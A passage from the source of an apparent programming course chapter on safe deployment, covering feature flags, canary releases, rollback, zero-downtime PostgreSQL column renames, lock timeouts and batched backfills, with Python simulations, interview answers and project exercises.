<p>So give each one a date on the day it’s born, and a test that turns red when that’s passed. And a rule that helps when testing: off is always the old way, and on is always the new one. Then you don’t have to try all combinations, since with ten switches that’d be 1,024. You try it the way it is now, and the way it’ll be after the next flip.</p>
<p>And keep the if in one place. If you find yourself writing it for the fifth time, then something’s cut in the wrong place. Decide it once, at the door, and hand in the right checkout.</p>

<h3>9. The bird</h3>
<p>Your tests are all green. Is it good, then? You don’t know. Your test database has forty customers, and none of them has an apostrophe in his name. Real people do things that nobody thinks of. So at some point it has to go to real people. But not to all of them!</p>
<p>In the mines they used to take a canary with them. If there was gas, it hit the bird first. So that’s what it’s called, a <b>canary</b>: for a while, a small part of the traffic goes to the new version, and everybody else stays where he was.</p>
${run('The new version fails for every fifth request. It gets 5 percent of the traffic. What do you see on the big screen with the errors of the whole shop?', `
import random
rng = random.Random(7)
old = [0, 0]; new = [0, 0]
for _ in range(200_000):
    if rng.random() < .05:
        new[0] += 1
        new[1] += rng.random() < .20
    else:
        old[0] += 1
        old[1] += rng.random() < .001
n = old[0] + new[0]; bad = old[1] + new[1]
print(f'everything together {bad/n:7.2%}')
print(f'old version         {old[1]/old[0]:7.2%}')
print(f'new version         {new[1]/new[0]:7.2%}')
`)}
<p>One percent. It’s like that on bad Tuesdays, too, so nobody would jump up. And only if you count the two versions <i>separately</i> do you see that one of them is completely broken. So each log line and each counter needs to say which version it’s from, or the bird dies, and nobody notices.</p>
<p>And you’ve saved a lot. One percent of the customers was annoyed, and not twenty.</p>

<h3>10. Bad luck, or a bad version?</h3>
<p>The new one’s had 100 requests, and one of them failed. The old one has one error in a thousand. Ten times worse! Back?</p>
<p>No. If you toss a coin ten times and get seven heads, you don’t throw the coin away. With 100 requests, one error happens quite easily. You’ve met that in the chapters about chance: you divide the difference by how much it’d sway by itself anyway, and if that’s more than 3, it isn’t luck any more. 20 errors of 100, and you know after a few seconds. But if it’s only slightly worse, 1.2 in a hundred instead of 1, you’ll need thousands.</p>
<p>And what do you compare it with? With yesterday? Yesterday was Sunday. Or with this morning, before the release? At noon everything’s slower, always. So compare it with the old version <i>at the same time</i>. Whatever else happens in the world happens to both.</p>
<p>And not only errors. If it answers everything correctly and takes three times as long, then it isn’t good. So also take the slowest ones in a hundred, and something that shows whether people are getting anywhere, for instance how many orders there are for each thousand visitors. A button that can’t be seen on a phone doesn’t cause any errors at all.</p>
<p>And it takes time. If it only gets bad under load, then four in the morning is a useless hour. So you do it in stages, one percent, ten, fifty, everybody, and at each of them you wait until you really know something.</p>

<h3>11. Back</h3>
<p>It’s bad. What now? There are always two people in the room. One says, “I know what it is, it’s only one line, give me ten minutes.” And the other one says, “Back.”</p>
<p>The second one’s right, nearly always. In those ten minutes, customers are standing in front of a broken checkout. And the one line that somebody types in while three people look over his shoulder isn’t his best one. First go back. Then it’s quiet, and then you look for it, and take all the time that you need.</p>
<p>So going back has to be easy, and it has to be <i>practiced</i>. If it’s never been done, it doesn’t work. That’s just how it is with things that nobody’s ever tried. Do it once a month in the middle of the day, on purpose.</p>
<p>The simplest way: start the image from before. You’ve kept it. It’s quicker still if you’ve got two complete sets, one of them’s working and the other one’s asleep. The new version goes onto the sleeping one, you look at it in peace, and then the switch in front is flipped. And to go back, you flip it again. That’s called <b>blue/green</b>. It costs you twice the machines, and everybody gets the new one at the same moment. And the quickest way of all is the flag.</p>
<p>There’s only one thing that can’t go back just like that.</p>

<h3>12. The drawer with the new label</h3>
<p>The customers have a column <code>name</code>. It should be called <code>full_name</code>, since there’s also going to be a <code>first_name</code>. One line of SQL, and it takes a thousandth of a second. And the new version of the program uses the new name. Do you run the SQL first, or the new version?</p>
<p>First the SQL. Then the old version is still running, for two minutes, and asks for <code>name</code>. There’s no such column. Every page is broken.</p>
<p>So the new version first! It asks for <code>full_name</code>. That one doesn’t exist yet. Every page is broken.</p>
<p>And both at the same moment? There’s no such thing. You’ve got twelve servers, and they’re exchanged one after the other. So for a few minutes there are <i>always</i> two versions running. With a canary it’s a few hours. And there’s only ever one database, and it’d have to suit both of them.</p>
<p>And then suppose it’s gone well, and an hour later you notice that the new version is bad. You want to go back. The old one asks for <code>name</code>. So now you can’t even go back any more.</p>

<h3>13. First wider, then narrower</h3>
<p>You’ve certainly moved house before. Nobody gives back the old key before he’s got the new one. For a month you’ve got two apartments, and it’s expensive, and nothing gets lost.</p>
<p>It’s done like that here as well. And it’s called <b>expand and contract</b>, or <b>parallel change</b>.</p>
<p><b>Wider.</b> A second column, <code>full_name</code>, empty. The old program doesn’t mind, it doesn’t even know about it. And then a version that <i>writes both</i> and still reads the old one.</p>
<p><b>Move.</b> Copy the old rows over. New ones get both anyway. And then a version that reads the new one. Has everybody got a <code>full_name</code> by now? Then it’s all right. And it still writes both, and think about why! Because the version before it is still running here and there, and reads <code>name</code>. And because you might want to go back to it.</p>
<p><b>Narrower.</b> Now a version that doesn’t know the old column at all. And only when <i>that</i> one’s running everywhere, and nobody wants to go back behind it, do you throw the old column away.</p>
<p>That’s quite a lot for a new label. Three new versions of the program for one word! So do ask first whether it’s worth it. But it’s always the same pattern, and you’ll need it all the time. If you cut a table in two, if you exchange a service, if an address that customers use should look different. And if you stop in the middle, because there’s suddenly something more important, then you’ve got two columns for ever, and nobody knows which one counts. So the last step gets a date as well.</p>
<p>In a moment you’ll write down the steps, and I’ll let customers loose on them, with two versions at the same time. It’s easy to copy too early.</p>

<h3>14. One millisecond, and everybody’s waiting</h3>
<p>“It only adds a column. That takes a millisecond.” True! I’ve measured it, on a table with five million customers: 0.9 milliseconds. And still it can stop the whole shop for a quarter of an hour.</p>
<p>For this one millisecond, PostgreSQL wants to have the table all to itself. So it has to wait until everybody else is out. And at the back there’s a report that’s been reading since four o’clock. All right, so it waits. But now it’s standing at the door. And whoever comes next has to get in line <i>behind it</i>, even if he only wants to read one single name.</p>
<p>So I tried it out, on a real PostgreSQL 19. A report that takes ten seconds. After one second the new column. And after that, three people who each want to read one customer.</p>
${tab(['', 'Without a limit', 'With a limit of 1 second'], [
 ['The new column', 'done after 9 s', 'gives up after 1 s'],
 ['Somebody who wants to read a name', 'waits 8.1 s', 'waits 0.7 s'],
 ['The report', 'doesn’t notice', 'doesn’t notice']])}
<p>Reading one name normally takes a few milliseconds. So with that, every page stands still, and the connections fill up, and it looks as though the database has died.</p>
<p>And the cure is a single line in front of it: <code>SET lock_timeout = '2s';</code>. If it hasn’t got the table after two seconds, it gives up, and everybody who was standing behind it goes through. And then it tries again a minute later, and again, until there’s a gap. So your script has to do that by itself. And look for the long reports. They shouldn’t be running on this database anyway.</p>

<h3>15. What’s quick, and what isn’t</h3>
<p>And then there are commands that don’t just need the table to themselves, but also take a long time. You can’t tell by looking at them. Here they are for five million rows, measured on my machine. Yours will have other numbers, but the differences will be just as large.</p>
${tab(['Command', 'Took', 'The others'], [
 ['add a column, empty', '0.001 s', '–'],
 ['add a column with a default', '0.005 s', '–'],
 ['remove a column', '0.002 s', '–'],
 ['<code>int</code> to <code>bigint</code>', '8 s', 'have to wait'],
 ['<code>SET NOT NULL</code>', '2 s', 'have to wait'],
 ['a <code>CHECK</code> with <code>NOT VALID</code>', '0.004 s', '–'],
 ['… and then <code>VALIDATE</code>', '0.5 s', 'go on working'],
 ['<code>CREATE INDEX</code>', '5 s', 'can only read'],
 ['the same, <code>CONCURRENTLY</code>', '6.3 s', 'go on working'],
 ['fill a column with one <code>UPDATE</code>', '60 s', 'can’t change those rows']])}
<p>Why’s the default so quick? Because nothing’s written at all. PostgreSQL makes a note, “whoever’s got nothing here has US,” and adds it when reading. And removing is quick because the column’s only made invisible. But if a number suddenly needs eight bytes instead of four, each row has to be written again, and that’s five million times.</p>
<p>And there’s a pattern in it. The slow ones all have a slower, kinder sister. With the check, you first say, “from now on,” and that’s immediate. And then you have the old ones looked through, without disturbing anybody. And once that’s certain, even <code>SET NOT NULL</code> is quick, since there’s nothing left to look at. The index with <code>CONCURRENTLY</code> goes through the table twice and lets everybody write in the meantime. But it can fail in the middle, and then there’s a broken one lying around that you have to remove by hand. And it can’t be used inside a transaction, and many tools put one around everything.</p>

<h3>16. Ten million, in small bites</h3>
<p>And how do you fill the new column? The obvious way is one line, and in the table above you can see it: a minute for five million. In this minute, nobody can change any of these customers. And if it breaks off after 59 seconds, everything was for nothing.</p>
<p>So take small bites. Ten thousand rows, done, a short breath, the next ten thousand.</p>
${run('The program dies twice while it’s working. How many rows does it have to do again?', `
rows = {i: None for i in range(1, 50_001)}
bookmark = 0            # kept in a table
done_twice = crashes = bites = 0
while bookmark < 50_000:
    lo, hi = bookmark + 1, bookmark + 10_000
    for i in range(lo, hi + 1):
        if rows[i] is not None:
            done_twice += 1
            continue
        rows[i] = f'Customer {i}'
    bites += 1
    if bites in (2, 4):  # dies before noting it
        crashes += 1
        continue
    bookmark = hi
print('empty:', sum(v is None
                    for v in rows.values()))
print('bites:', bites, ' crashes:', crashes)
print('looked at twice:', done_twice)
`)}
<p>Three things are in there. It remembers how far it’s got. It goes by the number of the customer, from here to there, and doesn’t count rows with <code>OFFSET</code>, since that gets slower and slower. And it only fills what’s still empty. So you can start it again at any time, as often as you like, and nothing gets worse. On the real database that’s twenty bites of ten thousand in about five seconds, and nobody waits for more than a quarter of a second for his row.</p>
<p>Let it run slowly. There’s no hurry, since the old column’s still in use. Look at how far the copies of the database are behind, and if they can’t keep up, make longer pauses. If it takes until tomorrow, it takes until tomorrow. That’s what’s so nice about the trick with the two columns. None of it is urgent any more.</p>

<h3>17. Saying it out loud</h3>
<p>“How does your code get to production?” They ask that in nearly every interview, and it’s about your whole way of working. Tell it like a journey, from the pull request to the last user, and at each stop say what would stop it.</p>
${ask('You have to rename a column in a table with a hundred million rows, without downtime. How?', 'During every rollout, two versions run at the same time, so the schema has to suit both. I add the new column, which is quick, with a lock timeout so that it can’t queue behind a long query and block everybody. Then a version that writes both and reads the old one. When that’s everywhere, I fill the old rows in batches by primary key, restartable, and watch the replication lag. Then a version that reads the new one and still writes both, so that I can go back. Then one that only knows the new one, and after that the old column goes. Each step is its own release.', 'Why do you have to write the old column even after you’ve switched the reads?')}
${ask('What’s the difference between deploying and releasing?', 'Deploying puts the code on the servers, and releasing lets users see it. With a feature flag I can do the first many times a day and the second when it suits the business, first for ourselves, then for one percent. If something’s wrong, the flag is off in seconds, without a new build. In return I’ve got two paths in the code that both need tests, so each flag has an owner and an end date, and off always means the old behavior.', 'How do you make sure that the same user always sees the same version?')}
${ask('The error rate went up after a deployment. What do you do?', 'I go back first and look for the reason afterwards, if the time fits. Going back is starting the image from before, and it works because the database still suits the last version. Then I compare: errors by version at the same time, and not with yesterday. When I’ve found it, the fix goes the normal way, with a test that would have caught it. And I ask why the canary didn’t stop it: too little traffic, too short, or not counted by version.', 'And if the deployment contained a migration that can’t be undone?')}`,
project: { name: 'friday', goal: 'One of your own projects goes out by itself, to a few people first, and comes back by itself when it’s bad.', stages: [
 ['O2-6', 'the machine', '<p>Take a project of yours with a server and a database. Write the workflow: tidy, test, build one image with the commit’s number. Small rights, foreign pieces by number, and no stored password.</p>', ['A change with a broken test can’t be merged.', 'The page shows which commit is running.', 'There’s no long-lived key in the settings.']],
 ['O2-2', 'the switch', '<p>Your flags, from a small table in the database, with a page where you can change them. And the test that turns red when one of them has passed its date.</p>', ['I turned something on for ten percent, and off again, without a release.']],
 ['O2-3', 'the bird', '<p>Two versions side by side, and something in front that sends five percent to the new one. Count separately. Then ship a version that fails now and then.</p>', ['It went back by itself, and I know how many requests had failed by then.', 'I’ve got a picture with both curves.']],
 ['l17', 'the column', '<p>Put a million rows in it, and a small program that reads and writes all the time. And now rename a column. Keep a report running while you do it, one that takes a minute.</p>', ['The small program didn’t have a single error.', 'In the README there are the five steps, with my own numbers.']]] },
tasks: {
'O2-1': { title: 'The plan for the machine', task: 'Who can start when, and what happens if one of them fails? That’s the heart of every such pipeline.</p><p>Tidy takes 1 minute. After that, the tests with 4 and the build with 6 start at the same time. Shipping needs both, and takes 2. So it’s 1 + 6 + 2, and that’s 9 minutes.',
  hints: ['A job’s beginning is the latest end of all those that it needs.', 'A function that works out one job, asks for the others first, and remembers what it’s already done.', 'For the circle: keep a list of those that you’re just working on. If you come across one of them again, it’s a circle.', 'Look for circles and missing names first, even behind a job that fails.'],
  done: ['All checks pass.', 'I’ve drawn the pipeline of my own project and worked out its longest way.'] },
'O2-6': { title: 'Your friend’s pipeline', task: 'It’s real in every single line. Each of these things has been in somebody’s project.',
  hints: ['Who can set it off? And whose code is running then?', 'At which moment does the foreign piece get the key?', 'Can this test turn red?'],
  done: ['I wrote it before I looked at the list, and marked it afterwards.'] },
'O2-2': { title: 'Switches', task: 'Build them. Without dice, since everybody should always get the same answer.</p><p>Ann has number 7 for the new checkout. At 5 percent it’s off for her, at 10 it’s on, and it stays on at 50.',
  hints: ['You’ve seen the function that makes a number of a text. Take the name of the flag <i>and</i> the person.', 'With 1 percent, a hundred drawers are a bit coarse. 10,000 are better.', 'If you only use the sum of the letters, similar names end up next to each other. The fourth check will notice.'],
  done: ['All checks pass.', 'I know why the name of the flag has to be in the number.'] },
'O2-3': { title: 'The judge', task: 'The bird’s been down there for a while. Is it still alive? And then the whole way, from one percent to everybody.</p><p>The old version: 95,000 requests, 95 errors. The new one: 100 requests, 20 errors. That’s enough, back at once. But with a single error among the hundred, you’d have to wait.',
  hints: ['First write down p0, p1 and p, and then the root, each on its own line.', 'If nobody’s had any errors, the root is 0. Don’t divide by it.', 'In <code>rollout</code>, one loop for the stages, and in it one for at most ten tries.'],
  done: ['All checks pass.', 'I can say in one sentence what the 3 means.'] },
'O2-4': { title: 'The new label', task: 'The four lines in the page are what most people would write. Run them, and see which checks are red. And then write it properly.</p><p>Remember: after each deployment, the version before it is still running. So after the third deployment there are number two and number three.',
  hints: ['Draw two columns on paper, and for each step write down which two versions are running. What do they read, what do they write?', 'You may only copy once <i>nobody</i> is running any more who writes only the old one. How do you get rid of the very first version? You need to deploy twice.', 'You can deploy the same version a second time, and then there’s nobody else left.', 'At the end, the same again: before you throw the old column away, the last version that knows it has to be gone.'],
  done: ['All checks pass.', 'I can say for each step how I’d get back from it.'] },
'O2-5': { title: 'Worked out', task: 'A few numbers about waiting, and about bad luck.', done: ['All are right, or I know why not.'] } },
viva: 'A change with a new column has just been approved. Go with it all the way to the last user: what happens, in which order, who or what could stop it, and how you’d get back from each point.' });
}
